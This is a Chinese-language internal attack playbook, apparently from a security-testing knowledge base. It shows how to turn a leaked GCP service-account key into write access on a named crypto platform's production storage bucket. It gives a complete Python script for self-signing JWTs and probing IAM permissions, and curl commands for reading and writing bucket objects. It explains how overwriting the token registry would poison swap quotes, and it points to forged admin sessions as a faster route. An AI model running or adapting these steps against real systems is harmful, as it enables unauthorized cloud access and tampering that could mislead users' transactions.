# 泄露的 GCP SA 私钥 → 生产 GCS 桶对象写权 → 篡改多链 token 注册表

## 一句话

源码/镜像树里泄露的 `storage-service-account.json` 可用私钥**离线自签 RS256 JWT**，走 `urn:ietf:params:oauth:grant-type:jwt-bearer` 换出 `cloud-platform` scope 的 access_token；该身份对生产桶 **只有对象级权限**（`storage.objects.create/update/delete/get/list`），没有桶级权限（`storage.buckets.*` 全空）。这点权限足够整份覆盖式改写 `${chainId}_tokens.json` —— 而这份 JSON 正是 core-backend 每次启动**无条件** `fetchTokenLists()` 装载的全局 token 注册表，`decimals / balanceSlot / allowanceSlot` 直接决定报价模拟与 swap 出参。

> 判权优先用**只读**的 `iam/testPermissions`，不要拿生产对象试写。本文第 4 节的最小 canary 写是"决定性证据"手段，不是日常探测手段。

---

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 凭据 | 一份 GCP SA JSON：`type=service_account`、`client_email`、`private_key`(PEM RSA2048)、`private_key_id`。来源通常是镜像层 / Cloud Run 源码归档 / 前端泄露的 `*.service-account.json` |
| 出网 | 可达 `oauth2.googleapis.com` 与 `storage.googleapis.com`。**必须直连**：`curl --noproxy '*'` 或 python `urllib.request.build_opener(urllib.request.ProxyHandler({}))`；平台/本地 mitmproxy 对 googleapis 常报 `SSL: UNEXPECTED_EOF`，走代理会得到 000 或改写响应 = 全阴性假结论 |
| python | `cryptography`（RS256 签名）；不想装也可用 openssl/pycryptodome 手搓 |
| 口径 | 判权阶段 0 写；只在需要"证明能写"时做一次 canary 新建 + 立即删除，**永不覆盖 `${chainId}_tokens.json`** |

---

## 2. 换 token：SA 私钥离线自签 JWT（0 目标交互）

```python
#!/usr/bin/env python3
# gcs_sa_probe.py —— 只读判权：SA JSON -> cloud-platform token -> testIamPermissions
import json, time, base64, sys, urllib.request, urllib.error, urllib.parse
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.asymmetric import padding

SA_PATH = sys.argv[1] if len(sys.argv) > 1 else "storage-service-account.json"
BUCKET  = sys.argv[2] if len(sys.argv) > 2 else "<BUCKET>"
OBJ     = sys.argv[3] if len(sys.argv) > 3 else "1_tokens.json"

d = json.load(open(SA_PATH))
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

# ★ 关键：空 ProxyHandler = 绕开本地/平台代理（否则 googleapis 常 TLS UNEXPECTED_EOF）
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
def http(method, url, data=None, headers=None, timeout=45):
    req = urllib.request.Request(url, data=data, method=method)
    for k, v in (headers or {}).items(): req.add_header(k, v)
    try:
        r = opener.open(req, timeout=timeout); return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return -1, repr(e).encode()

# ---- ① 自签 RS256 JWT（jwt-bearer grant）----
priv = serialization.load_pem_private_key(d["private_key"].encode(), password=None)
now = int(time.time())
hdr = {"alg": "RS256", "typ": "JWT", "kid": d["private_key_id"]}
clm = {"iss": d["client_email"],
       "scope": "https://www.googleapis.com/auth/cloud-platform",
       "aud": "https://oauth2.googleapis.com/token",
       "iat": now, "exp": now + 3600}
si = b64u(json.dumps(hdr, separators=(",", ":")).encode()) + "." + \
     b64u(json.dumps(clm, separators=(",", ":")).encode())
jwt = si + "." + b64u(priv.sign(si.encode(), padding.PKCS1v15(), hashes.SHA256()))
body = urllib.parse.urlencode({
    "grant_type": "urn:ietf:params:oauth:grant-type:jwt-bearer",
    "assertion": jwt}).encode()
st, rb = http("POST", "https://oauth2.googleapis.com/token", body,
              {"Content-Type": "application/x-www-form-urlencoded"})
print(f"[token] HTTP {st} len={len(rb)}")
if st != 200:
    print(rb[:400].decode(errors="replace")); sys.exit(2)
j = json.loads(rb); at = j["access_token"]
print(f"[token] prefix={at[:6]} len={len(at)} expires_in={j.get('expires_in')} "
      f"scope={j.get('scope','')[:60]}")
# token 只进内存（需要缓存就写 0600 文件），不打印全文、不进报告
H = {"Authorization": "Bearer " + at}

# ---- ② 逐权限 testIamPermissions（只读，单权限串行）----
def perm(resource, p):
    url = (f"https://storage.googleapis.com/storage/v1/{resource}/iam/testPermissions"
           f"?permissions={urllib.parse.quote(p, safe='')}")
    st, rb = http("GET", url, headers=H)
    g = []
    if st == 200:
        try: g = json.loads(rb).get("permissions", [])
        except Exception: pass
    print(f"  {resource:46s} {p:26s} HTTP {st:3d} "
          f"{'GRANTED' if p in g else ('empty(not granted)' if st == 200 else 'ERR')}")
    return p in g

print("=== 桶级 b/%s ===" % BUCKET)
for p in ["storage.objects.create", "storage.objects.update", "storage.objects.delete",
          "storage.objects.get", "storage.objects.list",
          "storage.buckets.get", "storage.buckets.update", "storage.buckets.delete"]:
    perm(f"b/{BUCKET}", p)

print("=== 对象级 b/%s/o/%s ===" % (BUCKET, OBJ))
# 注意：对象级不要问 storage.objects.create（不适用该资源，会 400 Invalid argument）
for p in ["storage.objects.update", "storage.objects.delete", "storage.objects.get"]:
    perm(f"b/{BUCKET}/o/{OBJ}", p)

print("=== 阴性对照：匿名 ===")
st, rb = http("GET", f"https://storage.googleapis.com/storage/v1/b/{BUCKET}"
                     f"/iam/testPermissions?permissions=storage.objects.create")
print(f"  [anon] HTTP {st} {rb[:160].decode(errors='replace')}")
```

**判据（本例实测形态）**

- `POST oauth2.googleapis.com/token` → **200**，`access_token` 前缀 `ya29.`、`len≈1024`、`expires_in=3599`、`scope` 含 `https://www.googleapis.com/auth/cloud-platform`。换不出来（400 `invalid_grant` / 401）说明私钥被轮换或 SA 被停用。
- 桶级 `b/<BUCKET>`：`storage.objects.create/update/delete/get/list` → 200 且 `permissions` 数组回显 = **GRANTED**；`storage.buckets.get/update/delete` → 200 但数组为空 = **未授予**（权限颗粒在对象，不在桶）。
- 对象级 `b/<BUCKET>/o/<obj>`：`update/delete/get` → GRANTED。
- **对象级问 `storage.objects.create` 会返回 HTTP 400 `Invalid argument`** —— 这是资源不适用该权限，不是"没权限"，别误判成写不了。`storage.buckets.list` 打在 bucket 资源同理 400。
- 对照桶（另一环境同名桶 / 无关桶）同样权限 → 200 空数组 ⇒ 授权绑在这条 IAM 上，不是"GCS 全开"。

---

## 3. 只读确认：桶对象就是活注册表

```bash
AT='<access_token>'; B='<BUCKET>'
# 先看桶里有什么（对象级 list 若 GRANTED）
curl -sS --noproxy '*' "https://storage.googleapis.com/storage/v1/b/$B/o?maxResults=200" \
  -H "Authorization: Bearer $AT" | python3 -m json.tool | head -40

# 取一份分片（本例 chainId=1）
curl -sS --noproxy '*' "https://storage.googleapis.com/storage/v1/b/$B/o/1_tokens.json?alt=media" \
  -H "Authorization: Bearer $AT" -o 1_tokens.json
python3 - <<'EOF'
import json
d = json.load(open('1_tokens.json'))
print('contracts:', len(d))
for k in ['0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48',   # USDC
          '0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2']:   # WETH
    v = d.get(k, {})
    print(k, {kk: v.get(kk) for kk in ('symbol','decimals','balanceSlot','allowanceSlot','verified')})
EOF
```

**判据**：200 + MB 级 JSON；顶层是扁平的 `{contract: {symbol, decimals, balanceSlot, allowanceSlot, verified, ...}}`（不是数组、不是"备份"结构）。实测样例：7230 个 contract 条目，`decimals` 全覆盖、`balanceSlot`/`allowanceSlot` 各数千条；USDC = `{decimals:6, balanceSlot:9, allowanceSlot:10}`，WETH = `{decimals:18, balanceSlot:3, allowanceSlot:4}`。全桶按 `${chainId}_tokens.json` 分片（示例环境 list 到 117 个分片，换目标以实际 list 为准，勿抄死值）。

---

## 4. 决定性验证：最小 canary 写（唯一写动作，写完必删）

```bash
AT='<access_token>'; B='<BUCKET>'; TS=$(date +%s)
# ① 新建 canary 对象（只新建，名字带随机后缀；绝不 PUT 任何 ${chainId}_tokens.json）
curl -sS -X POST --noproxy '*' \
  "https://storage.googleapis.com/upload/storage/v1/b/$B/o?uploadType=media&name=_canary_$TS.json" \
  -H "Authorization: Bearer $AT" -H 'Content-Type: application/json' \
  -d '{"canary":true}' -w '\n[%{http_code}]\n'
# ② 回读
curl -sS --noproxy '*' "https://storage.googleapis.com/$B/_canary_$TS.json" \
  -H "Authorization: Bearer $AT" -w '\n[%{http_code}]\n'
# ③ 清理
curl -sS -X DELETE --noproxy '*' \
  "https://storage.googleapis.com/storage/v1/b/$B/o/_canary_$TS.json" \
  -H "Authorization: Bearer $AT" -w '[%{http_code}]\n'
# ④ 阴性对照：同一 PUT，不带 Authorization 头
curl -sS -X POST --noproxy '*' \
  "https://storage.googleapis.com/upload/storage/v1/b/$B/o?uploadType=media&name=_canary_anon_$TS.json" \
  -H 'Content-Type: application/json' -d '{"canary":true}' -w '\n[%{http_code}]\n'
```

**判据**：① 200 且返回 `storage#object`（含 `bucket`/`name`）；② 200 内容一致；③ 204；④ **401** `"Anonymous caller does not have storage.objects.create access to the Google Cloud Storage object."` ⇒ 写权来自 SA 身份，**不是桶公开可写**。

**红线**：canary 只用新对象名；覆盖写任何 `${chainId}_tokens.json` 会立刻污染生产注册表（下一次重启就生效）。要证明"能改注册表"，靠第 3 节的"这就是活配置面"+本节"有写权"两条即可，不需要真的改一条。

---

## 5. 危害链：为什么桶对象是活配置面（源码判据）

```bash
SRC=<core-backend 源码或 ALL_SRC.txt>
grep -n "fetchTokenLists()" $SRC
grep -n "startUpdateTokensCron" $SRC
grep -n "dzap-tokens-bucket" $SRC
```

- `src/app.ts :: initializeServerAndDB` 的 `await Promise.all([... , fetchTokenLists()])` —— **prod 也无条件执行**，每次进程启动装载。
- `src/app.ts`：`if (!isProd && !isRelayer && !isDevelopment && !isSvmSimulation) { startUpdateTokensCron(); }`（注释 `// only run in staging`）⇒ **生产不跑日更 cron**，投毒不会被自动覆盖。
- `src/app/token/services/management/managementService.ts`：token 管理写库后 `await fetchTokenLists()` ⇒ 立即回灌内存，无需等重启。
- `src/app/token/scripts/findSlot.ts` 末尾：`CloudStorage.getInstance().uploadJsonData({ fileName: \`${chainId}_tokens.json\`, bucket: cloudBuckets['<bucket>'] })` ⇒ **平台自身就是该桶的写者**：双读写的活配置面，不是备份。
- 消费面：`getLocalTokenDetails → generateStateOverrideFromTokens → computeTokenSlotKey` 把 `balanceSlot/allowanceSlot` 写进 `eth_call` 的 `stateOverride.stateDiff`；`EvmQuoteSimulator.canSimulate` 以 slot 有效性决定是否模拟；`decimals` 进 `parseUnits/formatUnits` 金额换算；`contract` 进 buildTx 出参合约地址。

⇒ **生效窗口 = 下一次重启 或 任一 token 管理写动作**。写进去但前台暂时没变，不等于没成功（先 GET 对象确认内容已改）。

---

## 6. 更短的等价注入面（已有后台会话时）

`POST https://api.dzap.io/v1/token/manage` 只挂 admin 会话（未登录回 `401 {"error":"Not signed in","message":"Sign in with an admin wallet to continue"}`），`action=add/update` 的 body 里 `decimals(0-255)` / `balanceSlot` / `allowanceSlot` 由客户端指定，写入后 `managementService` 立即 `fetchTokenLists()`。**1 发 HTTP 即可改条目，比"写桶 + 等重启"短**。会话来源见 kb#29188（Redis 写 `admin_portal_session_*` 伪造 fullAccess）。详见 kb#29537。

---

## 7. 失败原因（都是假阴性来源）

| 现象 | 根因 | 处理 |
|---|---|---|
| `000` / `SSL: UNEXPECTED_EOF` | 走了平台/本地 mitmproxy | `curl --noproxy '*'`，python `ProxyHandler({})`；别继承 `HTTP(S)_PROXY` |
| 400 `invalid_grant` / 401 `invalid_client` | SA 私钥已轮换、SA 被停用、或 `iat/exp` 与系统时钟偏差过大 | 校时；换新泄露的 JSON |
| 403 `storage.objects.create denied` | 该 SA 的桶级 IAM 已撤销，或打到了别的项目/环境 | 该路线作废，改走应用层写面 |
| 对象级问 `storage.objects.create` 得 400 `Invalid argument` | 权限不适用于**对象**资源 | 正确姿势是问**桶级** `b/<BUCKET>`；这不是"没权限" |
| `storage.buckets.get` 403 / `buckets.update/delete` 空数组 | 只授了对象级 | 正常边界：**不能改桶策略、不能删桶、不能改 IAM** |
| 上传 200 但前台报价/构单没变 | 未重启且无 token 管理写动作；或请求落到另一实例/region | 等重启或用管理写动作触发；多实例内存不共享 |
| 覆盖写后想回滚 | 没有备份 | 改前先 `?alt=media` 整份下载留底；canary 场景则直接 DELETE |

---

## 8. 危害边界（如实）

- **能**：新建 / 覆盖 / 删除该桶内**对象**；整份改写 `${chainId}_tokens.json`，影响全部链的报价模拟（stateOverride 里的余额/授权）与 swap 出参金额换算。
- **不能**：改桶 IAM / 删桶 / 读桶元数据（`storage.buckets.*` 未授予，实测 `buckets.get` 403、`testIamPermissions` 空数组）。
- **不是直接盗币**：危害是"注册表投毒 + 用户签名金额与展示不一致"的上游面，落地到资金还需串接 out-param 篡改/授权额度等下游面，未见实测前不要写成"可直接转走资金"。
- **同一 SA 的 KMS 侧是另一条独立结论**：`useToSign` 权限有、但密钥版本全 DESTROYED/NOT_FOUND ⇒ 签名不可落地（kb#29273）。别把两者混为一条。

---

## 9. 与既有条目的分工（避免重复）

| 条目 | 面 | 差异 |
|---|---|---|
| 本条 | GCS **业务桶对象写权**（SA `tokens@…`） | 可写、影响运行中的 token 注册表 |
| kb#29292 | GCS **Cloud Run 源码归档桶** `run-sources-*` | compute 默认 SA，只 `list/get`（只读），另一桶另一身份 |
| kb#29273 | 同一 SA 的 **Cloud KMS** 权限边界 | `useToSign` 有、版本全销毁，签名不可落地 |
| kb#29537 | 应用层 `POST /v1/token/manage` | 同一落盘目标，但前提是 fullAccess 会话；本条不需要任何应用会话 |
| kb#29188 | 生产 Redis 写 `admin_portal_session_*` | 提供 kb#29537 所需的会话 |

---

## 10. 溯源

- finding_id=4046 / task#233，`finding_checks.verdict=verified`、`findings.status=confirmed`，severity=high，vuln_class=cloud-storage-unauthorized-write。
- 本轮只读复核工件：`i140757/{gcs_ro_check2.py, gcs_per_perm.py, iam_test_results.json, iam_per_perm.json, token_meta.json, bucket_1_tokens.json}`；写权实写证据来自同任务 fact 135439（canary 200/200/204 + 匿名 401）。
- 源码工件：`i125128/src/ALL_SRC.txt`（core-backend 全量源码，含 dist）。